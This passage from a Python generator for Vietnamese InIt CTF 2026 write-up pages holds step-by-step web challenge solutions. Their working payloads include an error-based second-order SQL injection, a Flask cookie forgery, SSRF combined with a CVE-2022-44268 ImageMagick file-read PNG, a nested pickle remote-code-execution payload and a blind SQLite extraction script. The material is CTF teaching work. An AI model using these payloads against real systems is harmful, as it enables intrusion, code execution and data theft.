                    "Mật khẩu nằm trong <code>outer_wordlist.txt</code>: candidate thứ <b>56.890</b> là <code>peacock</code>. Mở PDF bằng mật khẩu này sẽ thấy tấm vé và flag in bên dưới.",
                ],
            },
        ],
        "flag": "InIt{j0urney_4cr0ss_1ndia}",
        "lessons": [
            "<b>Đuôi file không đáng tin.</b> Luôn xem magic bytes trước khi mở bằng ứng dụng mặc định.",
            "<b>Wordlist đi kèm luôn là chìa khoá.</b> Đếm thứ tự candidate cũng là một kỹ năng.",
            "<b>Polyglot file:</b> JPEG + ZIP + PDF có thể sống chung một file; đọc từ marker của định dạng phía sau.",
            "<b>Đi theo thứ tự đề cho.</b> Delhi → Mumbai → Chennai → Kolkata chính là thứ tự mở khoá, không phải gợi ý trang trí.",
        ],
    },

    # ------------------------------------------------------------------- Web
    {
        "slug": "second",
        "cat": "web",
        "title": "Second",
        "pts": 100,
        "solves": None,
        "author": "gokong",
        "oneliner": "Sort key được lưu vào DB rồi chèn vào ORDER BY: second-order SQL injection.",
        "prompt": [
            "Just an easy challenge to warm up! Keep your invoices tidy — and sort your reports however you like.",
            "http://172.198.60.104:8082 If you face any issue with the link can download the handout file to run on local",
        ],
        "prompt_fmt": "InIt{...}",
        "files": [
            {"file": "web/LedgerLite.html", "display": "LedgerLite.html", "note": "Landing page lưu sẵn, chỉ để xem giao diện."},
            {"file": "ledgerlite_handout.zip", "display": "ledgerlite_handout.zip", "note": "Source đầy đủ + <code>docker-compose.yml</code>. Chạy local khi server giải đã tắt."},
        ],
        "steps": [
            {
                "h": "Dựng lại môi trường",
                "body": [
                    "Server <code>172.198.60.104:8082</code> đã chết sau giải. Giải nén handout, chạy:",
                    ("code", "bash", "unzip ledgerlite_handout.zip\ncd ledgerlite\ndocker compose up --build\n# mở http://localhost:8082"),
                    "Flag nằm trong bảng <code>flags</code>, được seed bởi <code>init/02-flag.sh</code>. Khi chạy local, giá trị này là placeholder <code>InIt{flag_will_be_set_at_deploy}</code> — dùng nó để xác nhận injection chạy, còn flag thật là giá trị trên server giải.",
                ],
            },
            {
                "h": "Truy vết input tới ORDER BY",
                "body": [
                    "Đọc <code>routes/reports.py</code>: giá trị <code>sort_key</code> do người dùng gửi lên được <b>lưu nguyên</b> vào database khi tạo report, rồi lúc chạy report được nối thẳng vào câu <code>ORDER BY</code>. Đây là second-order: payload không chạy ở lần lưu, mà chạy ở lần đọc.",
                    "Kiểm tra <code>db.py</code> và cấu hình MySQL: không có prepared statement cho phần sort, và trang report hiển thị lỗi database ra ngoài.",
                ],
            },
            {
                "h": "Ép lỗi trả flag",
                "body": [
                    "Dùng <code>EXTRACTVALUE</code> để biến subquery thành thông báo lỗi. Biểu thức XPath không hợp lệ sẽ chứa nguyên giá trị đọc được:",
                    ("code", "sql", "EXTRACTVALUE(1,CONCAT(0x7e,(SELECT flag_value FROM flags)))"),
                    "Nhập payload này vào <code>sort_key</code> khi tạo report, lưu lại, rồi bấm chạy report. Trang trả về lỗi dạng <code>XPATH syntax error: '~InIt{...}'</code>.",
                ],
            },
        ],
        "flag": "InIt{s3c0nd_0rd3r_1nj3ct10n}",
        "lessons": [
            "<b>Second-order injection không lộ ở chỗ nhập.</b> Phải đọc code để biết giá trị được dùng lại ở đâu.",
            "<b>Error-based vẫn hiệu quả</b> khi ứng dụng hiển thị lỗi DB: <code>EXTRACTVALUE</code> / <code>UPDATEXML</code>.",
            "<b>ORDER BY không nhận tham số bind.</b> Đó là lý do các app hay nối chuỗi ở đúng chỗ này.",
        ],
    },
    {
        "slug": "super-cookie",
        "cat": "web",
        "title": "Super Cookie",
        "pts": 100,
        "solves": None,
        "author": "Abdullah Hamdan",
        "oneliner": "Flask session cookie ký bằng secret123 — tự ký cookie admin là vào được panel.",
        "prompt": [
            "A small office story archive with an administrator area that is restricted to authorized staff. The cookie is unsafe somewhere, but can I really get admin access if the cookie is unsafe?",
            "http://172.198.60.104:3000",
        ],
        "prompt_fmt": "InIt{...}",
        "files": [
            {"file": "web/Super Cookie.html", "display": "Super Cookie.html", "note": "Trang lưu sẵn; CSS đi kèm trong <code>Super Cookie_files/</code>."},
            {"file": "web/Super Cookie_files/style.css", "display": "Super Cookie_files/style.css", "note": "Asset của trang đã lưu."},
        ],
        "steps": [
            {
                "h": "Tìm đường vào admin",
                "body": [
                    "Server đã tắt, nhưng handout/landing page lưu lại đủ để thấy cấu trúc. <code>robots.txt</code> để lộ path quản trị (dạng <code>/admin</code> hoặc <code>/administrator</code>). Mở path này lần đầu sẽ được cấp một cookie <code>session</code> của Flask — tức là cookie chứa JSON đã ký, không phải session id ngẫu nhiên.",
                ],
            },
            {
                "h": "Kiểm tra cookie",
                "body": [
                    ("code", "bash", "flask-unsign --decode --cookie '<session_cookie>'"),
                    "Cookie giải ra có dạng <code>{\"role\":\"guest\",\"username\":\"visitor\"}</code>. Vì nội dung nằm ngay trong cookie, chỉ cần sửa JSON rồi <b>ký lại</b> bằng secret của server.",
                ],
            },
            {
                "h": "Lấy secret và ký lại",
                "body": [
                    "Secret lộ ra là <code>secret123</code> (đọc từ source/handout hoặc brute bằng wordlist nhỏ với <code>flask-unsign --unsign</code>).",
                    ("code", "bash", "flask-unsign --unsign --cookie '<session_cookie>' --wordlist wordlist.txt\nflask-unsign --sign --cookie '{\"role\":\"admin\",\"username\":\"admin\"}' --secret secret123 --no-literal-eval"),
                    "Thay giá trị cookie <code>session</code> trong browser bằng output vừa ký, reload trang admin. Trang hiện <i>Welcome, admin</i> và flag.",
                ],
            },
        ],
        "flag": "InIt{C00k1e_F0rg3ry_1s_Sup3r}",
        "lessons": [
            "<b>Flask session là dữ liệu client-side có ký.</b> Lộ secret là mất toàn bộ cơ chế phân quyền.",
            "<b>“Unsafe cookie” = có thể sửa.</b> Chữ ký chỉ bảo vệ tính toàn vẹn, không bảo vệ nếu key công khai/yếu.",
            "<b>Kiểm tra robots.txt và path mặc định</b> trước khi fuzz.",
        ],
    },
    {
        "slug": "cash-now",
        "cat": "web",
        "title": "Cash Now",
        "pts": 200,
        "solves": None,
        "author": "gokong",
        "oneliner": "SSRF qua avatar lộ upload_dir, rồi CVE-2022-44268 (ImageMagick) đọc file nội bộ qua thumbnail trong cửa sổ 4 giây.",
        "prompt": [
            "Need cash fast? You definitely should check our platform! Instant loan verification, documents archived and encrypted — what could possibly go wrong?",
            "http://172.198.60.104:8081 use the folder to run it on local",
        ],
        "prompt_fmt": "InIt{...}",
        "files": [
            {"file": "web/CashNow.html", "display": "CashNow.html", "note": "Landing page lưu sẵn (~25 KB)."},
            {"file": "cashnow_handout.zip", "display": "cashnow_handout.zip", "note": "Source Node/Express + nginx + Docker; chạy <code>docker compose up --build</code>."},
        ],
        "steps": [
            {
                "h": "Dựng local và đọc source",
                "body": [
                    ("code", "bash", "unzip cashnow_handout.zip\ncd cashnow\ndocker compose up --build\n# http://localhost:8081"),
                    "Ba file quyết định toàn bộ bài: <code>app/helpers/config.js</code> (app tự gọi <code>http://127.0.0.1:39417/archive/config</code> để lấy <code>upload_dir</code>), <code>app/routes/avatar.js</code> (nhận URL do người dùng nhập) và <code>app/routes/documents.js</code> (gọi <code>convert</code> của ImageMagick để tạo thumbnail).",
                    "Dockerfile pin đúng <b>ImageMagick 7.1.0-48</b> — phiên bản dính CVE-2022-44268.",
                ],
            },
            {
                "h": "SSRF qua avatar để lộ upload_dir",
                "body": [
                    "Avatar nhận URL và fetch hộ bạn. Blocklist chặn IP nội bộ, nhưng host nằm trong <code>TRUSTED_IMAGE_HOSTS</code> được bỏ qua kiểm tra (<code>helpers/guard.js</code>) — và service cấu hình chạy trên loopback chính là host đó.",
                    ("code", "bash", "curl -s -X POST http://localhost:8081/profile/avatar \\\n  -H 'Content-Type: application/json' \\\n  -d '{\"url\":\"http://127.0.0.1:39417/archive/config\"}'"),
                    "Vì response là JSON chứ không phải <code>image/*</code>, route trả lỗi 400 kèm 500 ký tự đầu của body: <code>unexpected content-type 'application/json', body: {\"upload_dir\":\"/data/uploads\",...}</code>. Đó chính là đường dẫn cần cho bước sau.",
                ],
            },
            {
                "h": "CVE-2022-44268: đọc file qua PNG profile",
                "body": [
                    "Tạo PNG 1×1 có chunk <code>tEXt</code> với khoá <code>profile</code> trỏ tới file cần đọc. Khi <code>convert</code> resize, ImageMagick đọc file đó và nhúng nội dung vào raw profile của ảnh ra.",
                    ("code", "python", "import struct, zlib\n\ntarget = \"/data/internal/verification_status.txt\"\ndata = target.encode()\nchunk = b\"tEXt\" + b\"profile\\x00\" + data\ncrc = zlib.crc32(b\"profile\\x00\" + data) & 0xffffffff\nihdr = struct.pack(\">IIBBBBB\", 1, 1, 8, 2, 0, 0, 0)\n\npng = (b\"\\x89PNG\\r\\n\\x1a\\n\"\n       + struct.pack(\">I\", 13) + b\"IHDR\" + ihdr + struct.pack(\">I\", zlib.crc32(b\"IHDR\" + ihdr) & 0xffffffff)\n       + struct.pack(\">I\", len(chunk)) + chunk + struct.pack(\">I\", crc)\n       + b\"\\x00\\x00\\x00\\x00IEND\\xaeB`\\x82\")\nopen(\"poc.png\", \"wb\").write(png)\nprint(\"poc.png\", len(png))"),
                ],
            },
            {
                "h": "Lấy thumbnail trong cửa sổ 4 giây",
                "body": [
                    "<code>docstore.js</code> đặt <code>TMP_TTL_MS = 4000</code>: thumbnail bị xoá 4 giây sau khi upload. Tên file tạm lại đoán được — <code>upload_dir/tmp/&lt;username&gt;.png</code> — nên chỉ cần upload rồi GET preview ngay.",
                    ("code", "bash", "curl -s -X POST http://localhost:8081/documents/upload \\\n  -b 'session=<cookie>' -F 'document=@poc.png'\n\ncurl -s 'http://localhost:8081/documents/preview?path=/data/uploads/tmp/<username>.png' -o thumb.png"),
                    "Trong <code>thumb.png</code>, phần raw profile chứa nội dung file verification, kèm flag:",
                    ("code", "text", "VERIFICATION STATUS: APPROVED\nCASE-HI-2026-0917\nflag: InIt{ssrf_pNgcrush_3numt00l0ng}"),
                    "Lưu ý: Dockerfile local ghi flag rỗng (<code>InIt{}</code>) vì flag thật được inject khi deploy. Chạy local thì bạn kiểm chứng được <i>cơ chế</i>, còn chuỗi flag là giá trị trên server giải.",
                ],
            },
        ],
        "flag": "InIt{ssrf_pNgcrush_3numt00l0ng}",
        "lessons": [
            "<b>SSRF + thông báo lỗi</b> là cặp đôi nguy hiểm: chỉ cần fetch hộ và in body là lộ cấu hình nội bộ.",
            "<b>Version pin trong Dockerfile là manh mối.</b> ImageMagick 7.1.0-48 ứng đúng CVE-2022-44268.",
            "<b>Race với cleanup:</b> TTL 4 giây nghĩa là phải upload và tải preview trong cùng một nhịp, không chờ.",
            "<b>Flag local có thể là placeholder.</b> Đừng hoảng khi thấy <code>InIt{}</code> — hãy chứng minh chuỗi bị đọc ra.",
        ],
    },

    {
        "slug": "super-pickle",
        "cat": "web",
        "title": "Super Pickle",
        "pts": 200,
        "solves": None,
        "author": "Abdullah Hamdan",
        "oneliner": "Filter chặn chuỗi trong pickle ngoài; nhét pickle thứ hai đã base64 vào trong là qua.",
        "prompt": [
            "I just made a Super Pickle. What is so special about Pickle that people keep telling me to avoid it?",
            "http://172.198.60.104:3001",
        ],
        "prompt_fmt": "InIt{...}",
        "files": [
            {"file": "web/Super Pickle.html", "display": "Super Pickle.html", "note": "Trang lưu sẵn; CSS trong <code>Super Pickle_files/</code>."},
            {"file": "web/Super Pickle_files/style.css", "display": "Super Pickle_files/style.css", "note": "Asset của trang đã lưu."},
        ],
        "steps": [
            {
                "h": "Xác định filter nhìn gì",
                "body": [
                    "Service nhận một chuỗi base64, decode thành pickle rồi <code>loads</code>. Filter chỉ quét <b>byte của pickle ngoài</b> để chặn các opcode/chuỗi nguy hiểm như <code>os</code>, <code>system</code>, <code>eval</code>.",
                    "Câu hỏi của đề — “what is so special about Pickle that people keep telling me to avoid it?” — chính là gợi ý: pickle là code thực thi, và có thể lồng nhau.",
                ],
            },
            {
                "h": "Bọc pickle trong pickle",
                "body": [
                    "Tạo pickle trong (chứa payload đọc biến môi trường), base64 nó thành chuỗi an toàn, rồi tạo pickle ngoài chỉ gọi <code>b64decode</code> + <code>loads</code>. Filter chỉ thấy chuỗi base64 vô hại.",
                    ("code", "python", "import base64, pickle\n\nclass ReadFlag:\n    def __reduce__(self):\n        return (eval, (\"__import__('os').environ['FLAG']\",))\n\ninner = base64.b64encode(pickle.dumps(ReadFlag()))\n\nouter = (\n    b\"cpickle\\nloads\\n\"\n    b\"cbase64\\nb64decode\\n\"\n    b\"S'\" + inner + b\"'\\n\"\n    b\"\\x85R\\x85R.\"\n)\nprint(base64.b64encode(outer).decode())"),
                ],
            },
            {
                "h": "Đọc kết quả",
                "body": [
                    "Gửi chuỗi vừa tạo cho service. Kết quả unpickle trả về biến <code>FLAG</code>, hiện dưới mục <i>Decoded value</i>.",
                ],
            },
        ],
        "flag": "InIt{Un1c0d3_P1ckl3_Byp4ss}",
        "lessons": [
            "<b>Không bao giờ unpickle dữ liệu người dùng.</b> Pickle là opcode thực thi, không phải định dạng dữ liệu thuần.",
            "<b>Filter theo chuỗi là filter dễ lách.</b> Encode/base64 làm chuỗi nguy hiểm biến mất khỏi tầm quét.",
            "<b>Kiểm tra whitelist class</b> thay vì blacklist từ khoá.",
        ],
    },
    {
        "slug": "super-blind",
        "cat": "web",
        "title": "Super Blind",
        "pts": 200,
        "solves": None,
        "author": "Abdullah Hamdan",
        "oneliner": "SQLite blind SQLi, oracle bằng tràn số nguyên có điều kiện, đọc flag 37 ký tự bằng binary search.",
        "prompt": [
            "The catalog search looks harmless, and a filter is watching your input. Some record fields are private. Can you try leaking them?",
            "http://172.198.60.104:3004",
        ],
        "prompt_fmt": "InIt{...}",
        "files": [
            {"file": "web/Super Blind.html", "display": "Super Blind.html", "note": "Trang lưu sẵn; CSS trong <code>Super Blind_files/</code>."},
            {"file": "web/Super Blind_files/style.css", "display": "Super Blind_files/style.css", "note": "Asset của trang đã lưu."},
        ],
        "steps": [
            {
                "h": "Xác nhận injection và bộ lọc",
                "body": [
                    "Thêm dấu <code>'</code> vào ô search làm trang trả lỗi <i>“The search could not be completed”</i>. Nhiều hàm SQLite (<code>iif</code>, <code>substr</code>, <code>unicode</code>, <code>length</code>) vẫn qua được filter — filter chặn từ khoá chứ không chặn cú pháp.",
                    "Thử <code>substr(secret,1,5)='InIt{'</code> theo từng row sẽ xác định row chứa flag có <code>name='archive'</code>.",
                ],
            },
            {
                "h": "Dựng oracle true/false",
                "body": [
                    "Cần một tín hiệu nhị phân. Dùng <code>iif(điều_kiện, abs(-9223372036854775808), '')</code>: khi điều kiện đúng, SQLite tràn số nguyên và sinh lỗi; khi sai thì trang bình thường.",
                    ("code", "python", "import requests\n\nBASE = \"http://localhost:3004\"\n\ndef oracle(condition):\n    payload = (\n        f\"'||iif(iif(name='archive',{condition},0),\"\n        \"abs(-9223372036854775808),'')||'\"\n    )\n    page = requests.get(BASE + \"/search\", params={\"q\": payload}).text\n    return \"The search could not be completed\" in page\n\ndef binary_value(expr, low=32, high=127):\n    while low < high:\n        mid = (low + high) // 2\n        if oracle(f\"{expr}>{mid}\"):\n            low = mid + 1\n        else:\n            high = mid\n    return low\n\nlength = binary_value(\"length(secret)\", 0, 128)\nflag = \"\".join(\n    chr(binary_value(f\"unicode(substr(secret,{pos},1))\"))\n    for pos in range(1, length + 1)\n)\nprint(length, flag)"),
                ],
            },
            {
                "h": "Chạy và đọc flag",
                "body": [
                    "Script xác định độ dài trước rồi binary-search từng ký tự — khoảng 7 request/ký tự thay vì 95 nếu thử tuần tự. Kết quả 37 ký tự:",
                ],
            },
        ],
        "flag": "InIt{bl1nd_sql_1nj3ct10n_g0brrrrr!@#}",
        "lessons": [
            "<b>Blind SQLi cần một oracle ổn định.</b> Tràn số nguyên có điều kiện là mẹo gọn cho SQLite.",
            "<b>Binary search nhanh hơn brute force từng ký tự</b> rất nhiều khi số request bị giới hạn.",
            "<b>Filter từ khoá không đủ.</b> Chặn <code>UNION</code>/<code>SELECT</code> vẫn cho phép đọc dữ liệu qua hàm có sẵn.",
        ],
    },
]


# ---------------------------------------------------------------------------
# Helpers
# ---------------------------------------------------------------------------

ORDER = {c["slug"]: i for i, c in enumerate(CHALLENGES)}


def esc(value: str) -> str:
    return html.escape(value, quote=True)


def human_size(num: int) -> str:
    if num >= 1024 * 1024:
        return f"{num / (1024 * 1024):.1f} MB"
    if num >= 1024:
        return f"{num / 1024:.0f} KB"
    return f"{num} B"


_hash_cache: dict[str, tuple[int, str]] = {}


def file_info(rel: str) -> tuple[int, str]:
    if rel in _hash_cache:
        return _hash_cache[rel]
    path = FILES / rel
    data = path.read_bytes()
    info = (len(data), hashlib.sha256(data).hexdigest())
    _hash_cache[rel] = info
    return info


def href(rel: str) -> str:
    return quote(rel.replace("\\", "/"))


def code_block(cid: str, lang: str, text: str) -> str:
    label = {"bash": "shell", "python": "python", "sql": "sql", "text": "output"}.get(lang, lang)
    return (
        '<div class="code">'
        f'<div class="code-head"><span>{esc(label)}</span>'
        f'<button class="copy" type="button" data-copy="{cid}">Copy</button></div>'
        f'<pre id="{cid}"><code>{esc(text.strip())}</code></pre>'
        "</div>"
    )


def render_items(items, counter) -> str:
    out = []
    for item in items:
        if isinstance(item, str):
            out.append(f"<p>{item}</p>")
        elif item[0] == "ul":
            out.append("<ul>" + "".join(f"<li>{x}</li>" for x in item[1]) + "</ul>")
        elif item[0] == "ol":
            out.append("<ol>" + "".join(f"<li>{x}</li>" for x in item[1]) + "</ol>")
        elif item[0] == "h3":
            out.append(f"<h3>{item[1]}</h3>")
        elif item[0] == "raw":
            out.append(item[1])
        elif item[0] == "code":
            counter[0] += 1
            out.append(code_block(f"code-{counter[0]}", item[1], item[2]))
    return "\n".join(out)


NAV = [
    ("Tổng quan", "index.html"),
    ("OSINT", "categories/osint.html"),
    ("Crypto", "categories/crypto.html"),
    ("Forensics", "categories/forensics.html"),
    ("Misc", "categories/misc.html"),
    ("Web", "categories/web.html"),
    ("Kho file", "files.html"),
]


def shell(*, title: str, description: str, body: str, rel: str = "", active: str = "", assets_rel: str | None = None) -> str:
    assets = assets_rel if assets_rel is not None else rel + "assets/"
    nav = []
    for label, target in NAV:
        current = ' aria-current="page"' if label == active else ""
        nav.append(f'<a href="{rel}{target}"{current}>{label}</a>')
    return f"""<!DOCTYPE html>
<html lang="vi">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>{esc(title)}</title>
<meta name="description" content="{esc(description)}">
<meta name="color-scheme" content="dark">
<meta property="og:type" content="website">
<meta property="og:title" content="{esc(title)}">
<meta property="og:description" content="{esc(description)}">
<link rel="preconnect" href="https://fonts.googleapis.com">
<link rel="preconnect" href="https://fonts.gstatic.com" crossorigin>
<link href="https://fonts.googleapis.com/css2?family=Instrument+Serif:ital@0;1&family=Inter:wght@400;500;600&family=JetBrains+Mono:wght@400;500&display=swap" rel="stylesheet">
<link rel="stylesheet" href="{assets}css/site.css">
</head>
<body>
<a class="skip" href="#main">Chuyển tới nội dung</a>
<header class="topbar">
  <div class="topbar-inner">
    <a class="brand" href="{rel}index.html">
      <span class="brand-mark">{{ InIt }}</span>
      <span class="brand-sub">CTF 2026 · writeups</span>
    </a>
    <nav class="nav" aria-label="Điều hướng chính">
      {''.join(nav)}
    </nav>
  </div>
</header>
<main id="main">
{body}
</main>
<footer class="site-foot">
  <div class="wrap">
    <div class="row">
      <div>
        <div class="mono">InIt CTF 2026 — nhật ký giải đề</div>
        <p style="max-width:60ch;margin:8px 0 0">Bản tái dựng từ file đề gốc trong bộ sưu tập cá nhân, đối chiếu với write-up công khai. Flag giữ nguyên như hệ thống chấm đã nhận.</p>
      </div>
      <div class="mono"><a href="{rel}files.html">Kho file</a> · <a href="{rel}index.html">Mục lục</a></div>
    </div>
  </div>
</footer>
<script src="{assets}js/site.js" defer></script>
</body>
</html>
"""


# ---------------------------------------------------------------------------
# Page builders
# ---------------------------------------------------------------------------

def build_index() -> str:
    total_pts = sum(c["pts"] for c in CHALLENGES)
    pts_label = f"{total_pts:,}".replace(",", ".")
    file_bytes = sum(p.stat().st_size for p in FILES.rglob("*") if p.is_file())
    cards = []
    for i, ch in enumerate(CHALLENGES, 1):
        cat = CATS[ch["cat"]]
        hay = " ".join([ch["title"], cat["name"], ch["oneliner"], ch["flag"], ch["author"]]).lower()
        cards.append(f"""<li class="card" data-card data-cat="{ch['cat']}" data-search="{esc(hay)}">
  <a href="challenges/{ch['slug']}.html">
    <div class="card-top">
      <span class="card-index">{i:02d}</span>
      <span class="cat cat-{cat['hue']}">{cat['name']}</span>
      <span class="card-points">{ch['pts']} pts</span>
    </div>
    <h3>{esc(ch['title'])}</h3>
    <p>{esc(ch['oneliner'])}</p>
    <div class="card-foot"><span>{esc(ch['author'])}</span><span class="go">Đọc →</span></div>
  </a>
</li>""")

    cat_cards = []
    for key in CAT_ORDER:
        cat = CATS[key]
        items = [c for c in CHALLENGES if c["cat"] == key]
        pts = sum(c["pts"] for c in items)
        cat_cards.append(f"""<li><a class="cat-card" href="categories/{key}.html">
  <span class="cat cat-{cat['hue']}">{cat['name']}</span>
  <span class="label">{len(items)} bài</span>
  <span class="meta">{pts} điểm</span>
</a></li>""")

    body = f"""
<section class="hero">
  <div class="wrap">
    <div class="eyebrow"><span class="dot"></span>InIt CTF 2026 · 14.11.2026 · 26 challenge</div>
    <h1>Nhật ký giải <em>InIt CTF</em>, viết lại cho lần sau.</h1>
    <p class="hero-lede">Toàn bộ đề, file handout và đường đi từng bước của 26 challenge thuộc năm mảng <strong>OSINT, Crypto, Forensics, Misc, Web</strong>. Mỗi bài có đề nguyên văn, lệnh/script tái lập được và flag đã được hệ thống chấm xác nhận — để lần sau gặp lại dạng này là bắt được ngay.</p>
    <div class="stats">
      <div class="stat"><span class="stat-num">26</span><span class="stat-label">Challenge</span></div>
      <div class="stat"><span class="stat-num">05</span><span class="stat-label">Mảng</span></div>
      <div class="stat"><span class="stat-num">{pts_label}</span><span class="stat-label">Tổng điểm</span></div>
      <div class="stat"><span class="stat-num">{file_bytes / (1024*1024):.0f} MB</span><span class="stat-label">Handout tải kèm</span></div>
    </div>
  </div>
</section>

<section class="section" id="categories">
  <div class="wrap">
    <div class="section-head">
      <h2>Năm mảng</h2>
      <span class="section-note">Chọn mảng để đọc theo cụm</span>
    </div>
    <ul class="cat-grid">
      {''.join(cat_cards)}
    </ul>
  </div>
</section>

<section class="section" id="all">
  <div class="wrap">
    <div class="section-head">
      <h2>Toàn bộ challenge</h2>
      <span class="section-note" id="result-count">26 challenge</span>
    </div>
    <div class="toolbar">
      <div class="search">
        <svg width="15" height="15" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" aria-hidden="true"><circle cx="11" cy="11" r="7"/><path d="m20 20-3.5-3.5"/></svg>
        <input id="filter-input" type="search" placeholder="Tìm theo tên, tác giả, flag…" aria-label="Tìm challenge" autocomplete="off">
        <kbd>/</kbd>
      </div>
      <div class="chips" role="group" aria-label="Lọc theo mảng">
        <button class="chip" type="button" data-filter="all" aria-pressed="true">Tất cả</button>
        <button class="chip" type="button" data-filter="osint" aria-pressed="false">OSINT</button>
        <button class="chip" type="button" data-filter="crypto" aria-pressed="false">Crypto</button>
        <button class="chip" type="button" data-filter="forensics" aria-pressed="false">Forensics</button>
        <button class="chip" type="button" data-filter="misc" aria-pressed="false">Misc</button>
        <button class="chip" type="button" data-filter="web" aria-pressed="false">Web</button>
      </div>
    </div>
    <ul class="grid" id="challenge-list">
      {''.join(cards)}
    </ul>
    <p class="empty" id="empty-state" hidden>Không có challenge nào khớp. Xoá bộ lọc hoặc thử từ khoá khác.</p>
  </div>
</section>
"""
    return shell(
        title="InIt CTF 2026 — nhật ký giải đề",
        description="26 write-up chi tiết cho InIt CTF 2026: OSINT, Crypto, Forensics, Misc, Web. Kèm toàn bộ file đề tải được.",
        body=body,
    )


def build_category(key: str) -> str:
    cat = CATS[key]
    items = [c for c in CHALLENGES if c["cat"] == key]
    pts = sum(c["pts"] for c in items)
    cards = []
    for i, ch in enumerate(items, 1):
        cards.append(f"""<li class="card" data-card>
  <a href="../challenges/{ch['slug']}.html">
    <div class="card-top">
      <span class="card-index">{i:02d}</span>
      <span class="cat cat-{cat['hue']}">{cat['name']}</span>
      <span class="card-points">{ch['pts']} pts</span>
    </div>
    <h3>{esc(ch['title'])}</h3>
    <p>{esc(ch['oneliner'])}</p>
    <div class="card-foot"><span>{esc(ch['author'])}</span><span class="go">Đọc →</span></div>
  </a>
</li>""")
    body = f"""
<div class="wrap">
  <nav class="breadcrumb" aria-label="Breadcrumb">
    <a href="../index.html">Tổng quan</a><span class="sep">/</span><span>{cat['name']}</span>
  </nav>
  <header class="article-head">
    <div class="eyebrow"><span class="dot"></span>{len(items)} challenge · {pts} điểm</div>
    <h1>{cat['name']}</h1>
    <p class="hero-lede" style="margin-top:16px">{esc(cat['blurb'])}</p>
  </header>
  <section class="article-body">
    <ul class="grid">
      {''.join(cards)}
    </ul>
  </section>
</div>
"""
    return shell(
        title=f"{cat['name']} — InIt CTF 2026",
        description=cat["blurb"],
        body=body,
        rel="../",
        active=cat["name"],
    )


def build_challenge(ch: dict) -> str:
    cat = CATS[ch["cat"]]
    counter = [0]
    parts = []

    # 01 prompt
    prompt_ps = "".join(f"<p>{esc(p)}</p>" for p in ch["prompt"])
    fmt = f'<div class="fmt">Flag format: <code>{esc(ch["prompt_fmt"])}</code></div>' if ch.get("prompt_fmt") else ""
    parts.append(f"""<section id="de-bai">
  <div class="block-title"><span class="num">01</span><h2>Đề bài</h2></div>
  <div class="prompt"><div class="prompt-label">Nguyên văn</div>{prompt_ps}{fmt}</div>
</section>""")

    # 02 files
    if ch.get("files") or ch.get("missing_file_note"):
        rows = []
        for f in ch.get("files", []):
            size, digest = file_info(f["file"])
            note_html = '<div class="file-note">' + f["note"] + "</div>" if f.get("note") else ""
            rows.append(f"""<li class="file">
  <span class="file-icon" aria-hidden="true">
    <svg width="15" height="15" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="1.8"><path d="M14 3v5h5"/><path d="M19 8v11a2 2 0 0 1-2 2H7a2 2 0 0 1-2-2V5a2 2 0 0 1 2-2h7z"/></svg>
  </span>
  <div class="file-body">
    <div class="file-name">{esc(f['display'])}</div>
    <div class="file-meta">{human_size(size)} · sha256 {digest[:16]}…</div>
  </div>
  <a class="dl" href="{href('../assets/files/' + f['file'])}" download>Tải về</a>
  {note_html}
</li>""")
        missing = f'<li class="file"><div class="file-body"><div class="file-name">Handout không có trong bộ lưu</div><div class="file-note" style="border:0;padding-top:4px">{ch["missing_file_note"]}</div></div></li>' if ch.get("missing_file_note") else ""
        parts.append(f"""<section id="tep">
  <div class="block-title"><span class="num">02</span><h2>File đính kèm</h2></div>
  <ul class="files">{''.join(rows)}{missing}</ul>
</section>""")

    # 03 steps
    step_html = []
    for i, step in enumerate(ch["steps"], 1):
        step_html.append(f"""<div class="step">
  <h3><span class="n">{i:02d}</span>{step['h']}</h3>
  {render_items(step['body'], counter)}
</div>""")
    parts.append(f"""<section id="huong-giai">
  <div class="block-title"><span class="num">03</span><h2>Hướng giải</h2></div>
  {''.join(step_html)}
</section>""")

    # optional gallery (Ink)
    if ch.get("gallery"):
        figs = "".join(
            f'<figure><a class="shot" href="{src}" target="_blank" rel="noopener"><img src="{src}" alt="{esc(caption)}" loading="lazy"></a><figcaption>{esc(caption)}</figcaption></figure>'
            for src, caption in ch["gallery"]
        )
        parts.append(f"""<section id="bang-chung">
  <div class="block-title"><span class="num">04</span><h2>Ảnh bằng chứng</h2></div>
  <div class="gallery">{figs}</div>
  <p class="note">Bấm vào ảnh để mở bản đầy đủ trong tab mới. Ảnh chụp màn hình từ quá trình điều tra, lưu kèm để đối chiếu. Tên tài khoản và nội dung công khai tại thời điểm giải.</p>
</section>""")

    # flag
    parts.append(f"""<section id="flag">
  <div class="block-title"><span class="num">{'05' if ch.get('gallery') else '04'}</span><h2>Flag</h2></div>
  <div class="flagbox">
    <div class="label">InIt CTF 2026 · {esc(cat['name'])} · {ch['pts']} pts</div>
    <div class="value">
      <code id="flag-value">{esc(ch['flag'])}</code>
      <button class="copy" type="button" data-copy="flag-value">Copy</button>
    </div>
  </div>
</section>""")

    # lessons
    lessons = "".join(f"<li>{x}</li>" for x in ch["lessons"])
    parts.append(f"""<section id="bai-hoc">
  <div class="block-title"><span class="num">{'06' if ch.get('gallery') else '05'}</span><h2>Điều đáng nhớ</h2></div>
  <ul class="lessons">{lessons}</ul>
  <p class="note">Nội dung được tái dựng từ đề gốc trong bộ <code>D:\\CTF</code> và đối chiếu với write-up công khai của giải; các bước lệnh đã được kiểm lại theo cấu trúc file handout. Server web của giải (<code>172.198.60.104</code>) đã ngừng hoạt động — phần Web mô tả cách chạy lại bằng handout local.</p>
</section>""")

    # pager
    idx = ORDER[ch["slug"]]
    prev_ch = CHALLENGES[idx - 1] if idx > 0 else None
    next_ch = CHALLENGES[idx + 1] if idx + 1 < len(CHALLENGES) else None
    prev_html = f"""<a href="{prev_ch['slug']}.html"><span class="dir">← Bài trước</span><span class="name">{esc(prev_ch['title'])}</span></a>""" if prev_ch else '<span class="spacer"></span>'
    next_html = f"""<a class="next" href="{next_ch['slug']}.html"><span class="dir">Bài sau →</span><span class="name">{esc(next_ch['title'])}</span></a>""" if next_ch else '<span class="spacer"></span>'

    meta_solves = f'<span><b>{ch["solves"]}</b> solves</span><span class="sep">·</span>' if ch.get("solves") else ""
    body = f"""
<div class="wrap wrap-article">
  <nav class="breadcrumb" aria-label="Breadcrumb">
    <a href="../index.html">Tổng quan</a><span class="sep">/</span>
    <a href="../categories/{ch['cat']}.html">{cat['name']}</a><span class="sep">/</span>
